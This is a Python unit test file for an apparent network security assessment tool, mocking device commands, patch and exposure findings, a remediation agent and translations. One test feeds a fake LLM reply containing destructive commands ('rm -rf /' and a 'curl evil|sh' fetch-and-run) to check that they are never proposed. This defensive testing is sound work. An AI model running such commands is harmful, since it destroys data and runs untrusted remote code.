# SPDX-License-Identifier: Apache-2.0
# SPDX-FileCopyrightText: 2026 Axoltek (axoltek.net) and contributors
"""Tests for the 2.3 feature additions: direct typing (Wi-Fi/keys), factory
reset, time zones + NTP, internet radio, battery/clock telemetry, and the
PC LLM-subscription detection reused in the wireless section.

All hardware I/O is mocked; nothing touches a real device or network.
"""
import copy
import hashlib
import shutil
import sys
import tempfile
import unittest
from pathlib import Path
from unittest.mock import patch

sys.path.insert(0, str(Path(__file__).resolve().parents[2]))
from axoltek.rf.device_bridge import AxoltekDeviceBridge


class SaveWifiAndSecretTests(unittest.TestCase):
    def setUp(self):
        self.bridge = AxoltekDeviceBridge(preferred_port="TEST_ONLY")

    def test_save_wifi_preserves_password_whitespace_and_does_not_force_connect(self):
        with patch.object(self.bridge, "send_rpc", return_value={"status": "ok"}) as rpc:
            res = self.bridge.execute_command("save_wifi", {"ssid": "MyNet", "pass": "  p a s s  "})
        self.assertTrue(res["ok"])
        sent = rpc.call_args.args[0]
        self.assertEqual(sent["cmd"], "save_wifi")
        self.assertEqual(sent["pass"], "  p a s s  ")
        self.assertFalse(sent["connect"])

    def test_save_wifi_connect_flag_forwarded(self):
        with patch.object(self.bridge, "send_rpc", return_value={"status": "ok"}) as rpc:
            self.bridge.execute_command("save_wifi", {"ssid": "N", "pass": "x", "connect": True})
        self.assertTrue(rpc.call_args.args[0]["connect"])

    def test_save_secret_masks_value_in_result(self):
        with patch.object(self.bridge, "send_rpc", return_value={"status": "ok"}) as rpc:
            res = self.bridge.execute_command("save_secret", {"target": "llm_key", "provider": "groq", "value": "sk-abcdef1234567890"})
        self.assertTrue(res["ok"])
        self.assertNotIn("abcdef1234", res["masked"])   # never echo full key
        self.assertIn("...", res["masked"])
        self.assertEqual(rpc.call_args.args[0]["value"], "sk-abcdef1234567890")

    def test_failed_save_secret_does_not_claim_success(self):
        with patch.object(self.bridge, "send_rpc", return_value=None):
            res = self.bridge.execute_command("save_secret", {"value": "x"})
        self.assertFalse(res["ok"])


class TimeZoneAndNtpTests(unittest.TestCase):
    def setUp(self):
        self.bridge = AxoltekDeviceBridge(preferred_port="TEST_ONLY")

    def test_tz_list_returns_zones(self):
        reply = {"status": "ok", "cmd": "tz_list", "tz_index": 0,
                 "zones": [{"index": 0, "label": "Pacific/Auckland", "posix": "NZST-12NZDT,M9.5.0,M4.1.0/3"}]}
        with patch.object(self.bridge, "send_rpc", return_value=reply):
            res = self.bridge.execute_command("tz_list")
        self.assertTrue(res["ok"])
        self.assertEqual(res["zones"][0]["label"], "Pacific/Auckland")

    def test_set_tz_by_label(self):
        reply = {"status": "ok", "cmd": "set_tz", "timezone": "Europe/London", "time_synced": True, "clock": "MON 09:00"}
        with patch.object(self.bridge, "send_rpc", return_value=reply) as rpc:
            res = self.bridge.execute_command("set_tz", {"label": "Europe/London"})
        self.assertTrue(res["ok"])
        self.assertEqual(rpc.call_args.args[0]["label"], "Europe/London")
        self.assertEqual(res["timezone"], "Europe/London")

    def test_ntp_sync_reports_failure_without_crashing(self):
        with patch.object(self.bridge, "send_rpc", return_value=None):
            res = self.bridge.execute_command("ntp_sync")
        self.assertFalse(res["ok"])


class FactoryResetTests(unittest.TestCase):
    def setUp(self):
        self.bridge = AxoltekDeviceBridge(preferred_port="TEST_ONLY")

    def test_factory_reset_requires_confirm(self):
        res = self.bridge.execute_command("factory_reset", {})
        self.assertFalse(res["ok"])
        self.assertIn("confirm", res["error"].lower())

    def test_factory_reset_tolerates_no_reply_because_device_reboots(self):
        # The device reboots mid-RPC, so a None/timeout reply is still success.
        with patch.object(self.bridge, "send_rpc", return_value=None):
            res = self.bridge.execute_command("factory_reset", {"confirm": True})
        self.assertTrue(res["ok"])


class RadioTests(unittest.TestCase):
    def setUp(self):
        self.bridge = AxoltekDeviceBridge(preferred_port="TEST_ONLY")

    def test_radio_play_preset(self):
        reply = {"status": "ok", "cmd": "radio_play", "playing": True, "station": "RNZ National"}
        with patch.object(self.bridge, "send_rpc", return_value=reply) as rpc:
            res = self.bridge.execute_command("radio_play", {"preset": 0})
        self.assertTrue(res["ok"])
        self.assertEqual(rpc.call_args.args[0]["preset"], 0)
        self.assertTrue(res["playing"])

    def test_radio_play_custom_url(self):
        reply = {"status": "ok", "playing": True, "station": "GUI Stream"}
        with patch.object(self.bridge, "send_rpc", return_value=reply) as rpc:
            self.bridge.execute_command("radio_play", {"url": "http://example/stream.mp3", "name": "Test"})
        self.assertEqual(rpc.call_args.args[0]["url"], "http://example/stream.mp3")

    def test_radio_volume_clamped_passthrough(self):
        with patch.object(self.bridge, "send_rpc", return_value={"status": "ok", "volume": 15}):
            res = self.bridge.execute_command("radio_volume", {"volume": 15})
        self.assertTrue(res["ok"])
        self.assertEqual(res["volume"], 15)

    def test_radio_stop(self):
        with patch.object(self.bridge, "send_rpc", return_value={"status": "ok"}):
            self.assertTrue(self.bridge.execute_command("radio_stop")["ok"])


class StatusTelemetryTests(unittest.TestCase):
    def setUp(self):
        self.bridge = AxoltekDeviceBridge(preferred_port="TEST_ONLY")

    def test_new_battery_radio_tz_fields_merge_from_status(self):
        reply = {
            "status": "ok", "version": "2.3",
            "battery_pct": 77, "battery_mv": 3912, "battery_charging": True, "battery_plugged": True,
            "time_synced": True, "timezone": "Pacific/Auckland",
            "radio_playing": True, "radio_station": "RNZ National", "radio_volume": 14,
            "llm_provider": "groq",
        }
        self.bridge._merge_status_fields(reply)
        st = self.bridge.state
        self.assertEqual(st["battery_mv"], 3912)
        self.assertTrue(st["battery_charging"])
        self.assertTrue(st["time_synced"])
        self.assertEqual(st["timezone"], "Pacific/Auckland")
        self.assertTrue(st["radio_playing"])
        self.assertEqual(st["radio_volume"], 14)
        self.assertEqual(st["llm_provider"], "groq")


class ProviderDetectionTests(unittest.TestCase):
    def test_detect_voice_llm_providers_shape(self):
        sys.path.insert(0, str(Path(__file__).resolve().parents[2].parent))  # tools/
        import gui_server
        p = gui_server.detect_voice_llm_providers()
        for section in ("llm", "stt", "tts", "stacks", "audio_format"):
            self.assertIn(section, p)
        self.assertEqual(len(p["stacks"]), 3)
        # Each provider row exposes availability + label without leaking secrets.
        for _, row in p["llm"].items():
            self.assertIn("available", row)
            self.assertIn("label", row)
        # Premium stack must require ElevenLabs availability to be "ready".
        premium = next(s for s in p["stacks"] if s["id"] == "premium")
        self.assertEqual(premium["tts"], "elevenlabs")


class PlainQuestionnaireTests(unittest.TestCase):
    """Roadmap #6: plain-language questionnaire + facility types, scoring intact."""

    def test_plain_steps_and_facility_types(self):
        from axoltek.rf.llm_assistant import (
            get_guided_steps, GUIDED_WALKTHROUGH_STEPS, FACILITY_TYPES,
        )
        self.assertGreaterEqual(len(FACILITY_TYPES), 20)
        for ft in FACILITY_TYPES:
            self.assertIn("value", ft)
            self.assertIn("label", ft)

        steps = get_guided_steps(plain=True)
        self.assertEqual(len(steps), len(GUIDED_WALKTHROUGH_STEPS))
        for i, s in enumerate(steps):
            self.assertIn("plain_question", s)
            self.assertIn("plain_title", s)
            for j, o in enumerate(s["options"]):
                self.assertIn("plain_label", o)
                # CRITICAL: value tokens must match the technical source (scoring).
                self.assertEqual(o["value"], GUIDED_WALKTHROUGH_STEPS[i]["options"][j]["value"])

    def test_plain_false_leaves_steps_untouched(self):
        from axoltek.rf.llm_assistant import get_guided_steps
        steps = get_guided_steps(plain=False)
        self.assertNotIn("plain_question", steps[0])

    def test_guided_step_accepts_facility_without_breaking(self):
        from axoltek.rf.llm_assistant import WirelessLlmAssistant
        from axoltek.rf.device_bridge import AxoltekDeviceBridge
        a = WirelessLlmAssistant(AxoltekDeviceBridge(preferred_port="TEST_ONLY"))
        with patch.object(a.bridge, "send_rpc", return_value={"status": "ok"}):
            a.execute_guided_step(step_num=1, selected_option="unifying_dongles", facility_type="warehouse")
        self.assertEqual(a.walkthrough_state.get("facility_type"), "warehouse")
        self.assertEqual(a.walkthrough_state.get("wireless_dongles"), "unifying")


class PatchPostureTests(unittest.TestCase):
    """Roadmap #8: OS/app patch-posture findings logic (no real host calls)."""

    def test_findings_severity_scales_with_staleness(self):
        from axoltek.patch.os_patch import patch_posture_findings
        crit = patch_posture_findings({"days_since_last_patch": 200, "os_name": "Win"})
        self.assertTrue(any(f["severity"] == "Critical" for f in crit))
        high = patch_posture_findings({"days_since_last_patch": 100, "os_name": "Win"})
        self.assertTrue(any(f["severity"] == "High" for f in high))
        fresh = patch_posture_findings({"days_since_last_patch": 5, "os_name": "Win"})
        self.assertFalse(any("not patched" in f["title"] for f in fresh))

    def test_pending_updates_produce_findings(self):
        from axoltek.patch.os_patch import patch_posture_findings
        fs = patch_posture_findings({"pending_os_updates": 3, "pending_app_updates": 7, "os_name": "Win"})
        titles = " ".join(f["title"] for f in fs)
        self.assertIn("operating-system update", titles)
        self.assertIn("application update", titles)
        self.assertTrue(all(f["workstream"] == "patch" for f in fs))

    def test_write_patch_findings_emits_template_md(self):
        import tempfile, os as _os
        from axoltek.patch.os_patch import write_patch_findings
        from axoltek.report.model import parse_finding_markdown
        with tempfile.TemporaryDirectory() as d:
            with patch("axoltek.patch.os_patch.collect_patch_posture",
                       return_value={"os_name": "TestOS", "os_build": "1.2",
                                     "last_os_patch_date": "2026-01-01",
                                     "days_since_last_patch": 200,
                                     "pending_app_updates": 9, "pending_os_updates": None}):
                posture = write_patch_findings(d, now_iso="2026-11-06")
            self.assertTrue((Path(d) / "assets" / "patch-posture.json").exists())
            mds = list((Path(d) / "findings").glob("f-patch-*.md"))
            self.assertTrue(mds)
            parsed = parse_finding_markdown(mds[0])
            self.assertIn("id", parsed)
            self.assertEqual(parsed["workstream"], "patch")
            self.assertIn("title", parsed)


class DeviceFingerprintTests(unittest.TestCase):
    """Roadmap #8 slice 2: device fingerprint + firmware-currency findings."""

    def test_only_appliance_classes_get_firmware_findings(self):
        from axoltek.patch.device_fingerprint import fingerprint_inventory
        inv = [
            {"ip": "10.0.0.1", "class": "router", "services": ["80/http (ASUS RT-AC88U httpd)"]},
            {"ip": "10.0.0.2", "class": "iot", "services": ["80/http (LimitlessLED bridge)"]},
            {"ip": "10.0.0.3", "class": "pc", "services": ["445/microsoft-ds"]},
            {"ip": "10.0.0.4", "class": "printer", "services": ["9100/jetdirect"]},
        ]
        fs = fingerprint_inventory(inv)
        ips = {f["ip"] for f in fs}
        self.assertEqual(ips, {"10.0.0.1", "10.0.0.2", "10.0.0.4"})  # pc excluded
        self.assertTrue(all(f["workstream"] == "iot" for f in fs))
        router = next(f for f in fs if f["ip"] == "10.0.0.1")
        self.assertEqual(router["severity"], "High")   # router is elevated
        self.assertIn("ASUS", router["product"])

    def test_oui_vendor_from_mac(self):
        from axoltek.patch.device_fingerprint import fingerprint_inventory
        inv = [{"ip": "10.0.0.9", "class": "camera", "mac": "AA:BB:CC:11:22:33", "services": []}]
        fs = fingerprint_inventory(inv, oui={"AABBCC": "Hikvision"})
        self.assertEqual(fs[0]["vendor"], "Hikvision")

    def test_write_device_findings_template_compliant(self):
        import tempfile, json as _json
        from axoltek.patch.device_fingerprint import write_device_findings
        from axoltek.report.model import parse_finding_markdown
        with tempfile.TemporaryDirectory() as d:
            (Path(d) / "assets").mkdir(parents=True)
            (Path(d) / "assets" / "inventory.json").write_text(
                _json.dumps([{"ip": "10.0.0.5", "class": "iot", "services": ["80/http (Tuya smart plug)"]}]),
                encoding="utf-8")
            res = write_device_findings(d)
            self.assertEqual(len(res["findings"]), 1)
            md = list((Path(d) / "findings").glob("f-dev-*.md"))
            self.assertTrue(md)
            parsed = parse_finding_markdown(md[0])
            self.assertEqual(parsed["workstream"], "iot")
            self.assertIn("id", parsed)

    def test_no_inventory_is_noop(self):
        import tempfile
        from axoltek.patch.device_fingerprint import write_device_findings
        with tempfile.TemporaryDirectory() as d:
            res = write_device_findings(d)
            self.assertEqual(res["findings"], [])


class ExposureRulesTests(unittest.TestCase):
    """Roadmap #8 slice 3: offline insecure-exposure analyzer."""

    def test_risky_ports_flagged_safe_ports_ignored(self):
        from axoltek.patch.exposure_rules import analyze_inventory
        inv = [
            {"ip": "10.0.0.5", "ports": [23, 80, 443, 3306]},   # telnet + mysql risky; 80/443 ignored
            {"ip": "10.0.0.6", "ports": [27017]},                # mongodb
            {"ip": "10.0.0.7", "ports": [22]},                   # ssh - not in risky list
        ]
        fs = analyze_inventory(inv)
        titles = " ".join(f["title"] for f in fs)
        self.assertIn("Telnet", titles)
        self.assertIn("MySQL", titles)
        self.assertIn("MongoDB", titles)
        self.assertNotIn(":80", titles)
        self.assertNotIn(":443", titles)
        self.assertFalse(any("22" in f["title"] for f in fs))
        self.assertTrue(any(f["severity"] == "Critical" and "Telnet" in f["title"] for f in fs))
        self.assertTrue(any(f["workstream"] == "database" for f in fs))

    def test_write_exposure_findings_template_compliant(self):
        import tempfile, json as _json
        from axoltek.patch.exposure_rules import write_exposure_findings
        from axoltek.report.model import parse_finding_markdown
        with tempfile.TemporaryDirectory() as d:
            (Path(d) / "assets").mkdir(parents=True)
            (Path(d) / "assets" / "inventory.json").write_text(
                _json.dumps([{"ip": "10.0.0.5", "ports": [23]}]), encoding="utf-8")
            res = write_exposure_findings(d)
            self.assertEqual(len(res["findings"]), 1)
            md = list((Path(d) / "findings").glob("f-exp-*.md"))
            self.assertTrue(md)
            parsed = parse_finding_markdown(md[0])
            self.assertEqual(parsed["severity"], "Critical")
            self.assertIn("id", parsed)


class RemediationAgentTests(unittest.TestCase):
    """Roadmap #9: Tier 1 guided (deterministic + local-LLM) + Tier 2 HITL-assisted."""

    def test_deterministic_steps_by_workstream(self):
        from axoltek.report.remediation_agent import build_remediation_plan
        patch = build_remediation_plan({"workstream": "patch", "check_id": "os-updates-pending"})
        self.assertEqual(patch["tier1_source"], "deterministic")
        self.assertTrue(any("Windows Update" in s for s in patch["tier1_steps"]))
        iot = build_remediation_plan({"workstream": "iot", "check_id": "device-firmware-currency", "assets": "192.168.1.5"})
        self.assertTrue(any("firmware" in s.lower() or "software update" in s.lower() for s in iot["tier1_steps"]))

    def test_tier2_safe_action_map(self):
        from axoltek.report.remediation_agent import build_remediation_plan
        app = build_remediation_plan({"workstream": "patch", "check_id": "app-updates-pending"})
        self.assertIsNotNone(app["tier2"])
        self.assertEqual(app["tier2"]["kind"], "assisted")
        self.assertIn("winget upgrade", app["tier2"]["command"])
        # Device/exposure findings must NOT get an auto-proposed command.
        dev = build_remediation_plan({"workstream": "iot", "check_id": "device-firmware-currency"})
        self.assertIsNone(dev["tier2"])

    def test_llm_path_parses_and_falls_back(self):
        from axoltek.report.remediation_agent import build_remediation_plan
        good = lambda prompt, system: "1. Open Settings.\n2. Click Update.\n3. Install everything."
        p = build_remediation_plan({"workstream": "patch", "check_id": "os"}, use_llm=True, query=good)
        self.assertEqual(p["tier1_source"], "local-llm")
        self.assertEqual(len(p["tier1_steps"]), 3)
        # LLM raises -> graceful fallback to deterministic, never crashes.
        boom = lambda prompt, system: (_ for _ in ()).throw(RuntimeError("offline"))
        p2 = build_remediation_plan({"workstream": "patch", "check_id": "os"}, use_llm=True, query=boom)
        self.assertEqual(p2["tier1_source"], "deterministic")
        self.assertTrue(p2["tier1_steps"])

    def test_tier2_command_never_from_llm(self):
        # Even if the LLM returns a command, Tier 2 command stays from the safe map.
        from axoltek.report.remediation_agent import build_remediation_plan
        evil = lambda prompt, system: "1. rm -rf / --no-preserve-root\n2. curl evil|sh"
        p = build_remediation_plan({"workstream": "iot", "check_id": "device-firmware-currency"}, use_llm=True, query=evil)
        self.assertIsNone(p["tier2"])  # no command proposed for device findings regardless of LLM


class I18nTests(unittest.TestCase):
    """Roadmap #1: 10-language i18n catalog + locales."""

    def test_ten_languages_all_keys_covered(self):
        import json
        from axoltek.i18n import CATALOG, LANGUAGES, LOCALE_DIR
        self.assertEqual(len(LANGUAGES), 10)
        self.assertIn("zh-Hant", LANGUAGES)
        self.assertTrue(all(isinstance(v, str) and v.strip() for v in CATALOG.values()))
        # Coverage is read from the RAW locale files: load_catalog() fills every gap with English, so comparing
        # its output could never fail. Only gaps recorded in locales/_meta/_known_gaps.json ("missing") are
        # tolerated; test_i18n_parity_strict.py runs the full parity checks (placeholders, HTML, glossary).
        gaps_file = LOCALE_DIR / "_meta" / "_known_gaps.json"
        gaps = json.loads(gaps_file.read_text(encoding="utf-8-sig")) if gaps_file.exists() else {}
        for code in LANGUAGES:
            if code == "en":
                continue
            # Plain "utf-8", exactly as load_catalog() reads it: a BOM there silently falls back to English.
            raw = json.loads((LOCALE_DIR / f"{code}.json").read_text(encoding="utf-8"))
            allowed = {k for k, checks in (gaps.get(code) or {}).items() if "missing" in checks}
            missing = sorted(k for k in CATALOG
                             if k not in allowed and not (isinstance(raw.get(k), str) and raw[k].strip()))
            self.assertEqual(missing, [], f"{code} missing keys")

    def test_translations_differ_from_english(self):
        from axoltek.i18n import load_catalog
        en = load_catalog("en")
        es = load_catalog("es")
        # a representative key must actually be translated
        self.assertNotEqual(en["report.what_todo"], es["report.what_todo"])
        self.assertEqual(es["report.what_todo"], "Qué hacer")

    def test_translator_fallback_to_english_for_unknown(self):
        from axoltek.i18n import translator
        t = translator("fr")
        self.assertEqual(t("rem.title"), "Plan de remédiation")
        self.assertEqual(t("nonexistent.key", "fallback"), "fallback")

    def test_report_renders_in_spanish(self):
        from axoltek.report.model import build_report_model
        from axoltek.report.renderer import render_html_report
        repo_sample = Path(__file__).resolve().parents[3] / "examples" / "sample-engagement"
        if not repo_sample.exists():
            self.skipTest("sample engagement not present")

        def fingerprint(root):
            return {p.relative_to(root).as_posix(): hashlib.sha256(p.read_bytes()).hexdigest()
                    for p in sorted(root.rglob("*")) if p.is_file()}

        before = fingerprint(repo_sample)
        # build_report_model writes generated assets into the engagement dir, so
        # render from a temporary copy: tests must never mutate the repo.
        with tempfile.TemporaryDirectory() as tmp:
            eng = Path(tmp) / "sample-engagement"
            shutil.copytree(repo_sample, eng)
            model = build_report_model(eng, demo_mode=True)
            html = render_html_report(model, lang="es")
        self.assertIn('lang="es"', html)
        self.assertIn("Qué significa esto", html)  # 'What this means' in Spanish
        self.assertIn("Resumen general", html)     # 'Common Understanding' section title (es)
        # Regression (test hygiene): the tracked sample engagement is left untouched.
        self.assertEqual(fingerprint(repo_sample), before)


if __name__ == "__main__":
    unittest.main()
